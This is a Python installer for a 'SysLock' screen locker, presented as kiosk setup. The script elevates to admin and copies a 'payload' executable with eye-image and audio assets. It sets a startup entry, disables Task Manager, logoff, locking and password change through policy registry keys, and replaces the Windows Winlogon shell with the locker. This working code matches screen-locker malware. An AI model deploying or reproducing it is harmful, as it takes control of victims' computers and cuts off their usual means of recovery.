import os
import sys
import json
import base64
import hashlib
import tempfile
import shutil
import ctypes
import traceback
import winreg

try:
    import getpass
except Exception:
    getpass = None

TARGET_DIR = r"C:\Lockdown"
TARGET_EXE = os.path.join(TARGET_DIR, "mainLock.exe")
RESTORE_EXE_TARGET = os.path.join(TARGET_DIR, "restoreSyslock.exe")
STARTUP_NAME = "SysLock"
CONFIG_PATH = r"C:\ProgramData\SysLock\config.json"

KEY_WOW64_64KEY = getattr(winreg, "KEY_WOW64_64KEY", 0)
KEY_READ_WRITE = winreg.KEY_READ | winreg.KEY_WRITE

SW_SHOWNORMAL = 1

def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False

def script_dir() -> str:
    return os.path.dirname(os.path.abspath(sys.argv[0]))

def this_exe_path() -> str:
    return os.path.abspath(sys.argv[0])

def resource_path(relative_path: str) -> str:
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.dirname(os.path.abspath(sys.argv[0]))
    
    return os.path.join(base_path, relative_path)

def ensure_console_for_prompt():
    try:
        if sys.stdin and sys.stdin.fileno() >= 0:
            return
    except Exception:
        pass
    if not ctypes.windll.kernel32.AttachConsole(-1):
        ctypes.windll.kernel32.AllocConsole()
        ctypes.windll.kernel32.SetConsoleTitleW("SysLock Setup")
    try:
        import msvcrt, os as _os
        for handle, mode, std in [(ctypes.windll.kernel32.GetStdHandle(-10), "r", 0),  # STD_INPUT_HANDLE
                                  (ctypes.windll.kernel32.GetStdHandle(-11), "w", 1),  # STD_OUTPUT_HANDLE
                                  (ctypes.windll.kernel32.GetStdHandle(-12), "w", 2)]: # STD_ERROR_HANDLE
            if handle and handle != ctypes.c_void_p(-1).value:
                fd = msvcrt.open_osfhandle(handle, 0)
                if std == 0:
                    sys.stdin = open(fd, mode, buffering=1)
                elif std == 1:
                    sys.stdout = open(fd, mode, buffering=1)
                else:
                    sys.stderr = open(fd, mode, buffering=1)
    except Exception:
        pass

def elevate_with_args(args: list[str]) -> bool:
    params = " " + " ".join(args) if args else ""
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", this_exe_path(), params, None, SW_SHOWNORMAL)
        return False
    except Exception as e:
        print(f"[!] Elevation failed: {e}")
        return False

def derive_scrypt_config(password_bytes: bytes, N=2**14, r=8, p=1, dklen=32) -> dict:
    salt = os.urandom(16)
    dk = hashlib.scrypt(password_bytes, salt=salt, n=N, r=r, p=p, dklen=dklen)
    return {
        "kdf": "scrypt",
        "salt": base64.b64encode(salt).decode(),
        "hash": base64.b64encode(dk).decode(),
        "params": {"n": N, "r": r, "p": p}
    }

def prompt_password_twice() -> bytes:
    ensure_console_for_prompt()

    def masked(prompt: str) -> str:
        if getpass:
            return getpass.getpass(prompt)
        return input(prompt)

    pw1 = masked("Set SysLock password: ")
    pw2 = masked("Confirm password: ")
    if not pw1:
        print("[!] Empty password is not allowed.")
        sys.exit(1)
    if pw1 != pw2:
        print("[!] Passwords do not match.")
        sys.exit(1)
    return pw1.encode("utf-8")

def write_final_config(cfg: dict):
    os.makedirs(os.path.dirname(CONFIG_PATH), exist_ok=True)
    with open(CONFIG_PATH, "w") as f:
        json.dump(cfg, f)
    print(f"[+] Saved password config: {CONFIG_PATH}")

def add_to_startup(exe_path: str):
    try:
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(key, STARTUP_NAME, 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.CloseKey(key)
        print(f"[+] Startup entry set to: {exe_path}")
    except Exception as e:
        print(f"[!] Failed to add to startup: {e}")

def disable_ctrl_alt_del():
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        for name in ("DisableTaskMgr", "DisableChangePassword", "DisableLockWorkstation"):
            winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)

        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer")
        winreg.SetValueEx(key, "NoClose", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)

        key = winreg.CreateKeyEx(
            winreg.HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
            0, KEY_READ_WRITE | KEY_WOW64_64KEY
        )
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.SetValueEx(key, "HideFastUserSwitching", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)

        key = winreg.CreateKeyEx(
            winreg.HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer",
            0, KEY_READ_WRITE | KEY_WOW64_64KEY
        )
        winreg.SetValueEx(key, "NoLogoff", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)

        print("[+] Ctrl+Alt+Del features disabled.")
    except Exception as e:
        print(f"[!] Failed to set lockdown registry keys:\n{e}")

def copy_payload() -> str | None:
    try:
        os.makedirs(TARGET_DIR, exist_ok=True)
        src_dir = script_dir()

        main_src = os.path.join(src_dir, "mainLock.exe")
        if not os.path.exists(main_src):
            print("[!] mainLock.exe not found next to setup_kiosk.exe.")
            return None

        shutil.copy2(main_src, TARGET_EXE)
        print(f"[+] mainLock.exe copied to {TARGET_EXE}")

        restore_src = os.path.join(src_dir, "restoreSyslock.exe")
        if os.path.exists(restore_src):
            shutil.copy2(restore_src, RESTORE_EXE_TARGET)
            print(f"[+] restoreSyslock.exe copied to {RESTORE_EXE_TARGET}")
        else:
            print("[*] restoreSyslock.exe not found next to setup_kiosk.exe (OK if embedded).")

        for asset in ("audio.wav", "eye.gif"):
            found_path = None
            candidates = [
                resource_path(asset),
                resource_path(os.path.join("assets", asset)),
                os.path.join(src_dir, asset),
                os.path.join(src_dir, "assets", asset),
                os.path.join(os.path.dirname(src_dir), "assets", asset),
            ]

            for p in candidates:
                if os.path.exists(p):
                    found_path = p
                    break

            if found_path:
                shutil.copy2(found_path, os.path.join(TARGET_DIR, asset))
                print(f"[+] {asset} copied from {found_path} to {TARGET_DIR}")
            else:
                print(f"[*] {asset} not found in any expected location.")

        return TARGET_EXE
    except Exception as e:
        print(f"[!] Failed to copy payload:\n{e}")
        return None


def replace_shell_with_mainlock():
    try:
        if not os.path.exists(TARGET_EXE):
            print(f"[!] Target shell not found: {TARGET_EXE}")
            return
        key = winreg.OpenKey(
            winreg.HKEY_LOCAL_MACHINE,
            r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
            0, KEY_READ_WRITE | KEY_WOW64_64KEY
        )
        winreg.SetValueEx(key, "Shell", 0, winreg.REG_SZ, TARGET_EXE)
        winreg.CloseKey(key)
        print("[+] Replaced Windows shell with mainLock.exe")
    except Exception as e:
        print(f"[!] Could not replace shell with mainLock.exe: {e}")

if __name__ == "__main__":
    try:
        if not this_exe_path().lower().endswith(".exe"):
            print("[!] Compile this script to an .exe before running.")
            sys.exit(1)

        pw_bytes = prompt_password_twice()
        cfg = derive_scrypt_config(pw_bytes)
        try:
            pw_bytes = b"\x00" * len(pw_bytes)
        except Exception:
            pass

        if not is_admin():
            tmp_cfg = os.path.join(tempfile.gettempdir(), f"syslock_cfg_{os.getpid()}.json")
            with open(tmp_cfg, "w") as f:
                json.dump(cfg, f)
            print("[*] Elevating to admin...")
            _ = elevate_with_args(["--config-tmp", f'"{tmp_cfg}"'])
            sys.exit(0)

        cfg_path = None
        if len(sys.argv) >= 3 and sys.argv[1] == "--config-tmp":
            cfg_path = sys.argv[2].strip('"')

        if cfg_path:
            with open(cfg_path, "r") as f:
                cfg = json.load(f)
            try:
                os.remove(cfg_path)
            except Exception:
                pass

        write_final_config(cfg)

        exe_path = copy_payload()
        if exe_path:
            add_to_startup(exe_path)
            disable_ctrl_alt_del()
            replace_shell_with_mainlock()
            print("[✓] Kiosk setup complete. Reboot to apply shell change.")

    except Exception:
        try:
            with open(os.path.join(script_dir(), "AdminSetup_error.log"), "a") as f:
                f.write(traceback.format_exc())
        except Exception:
            pass
        raise
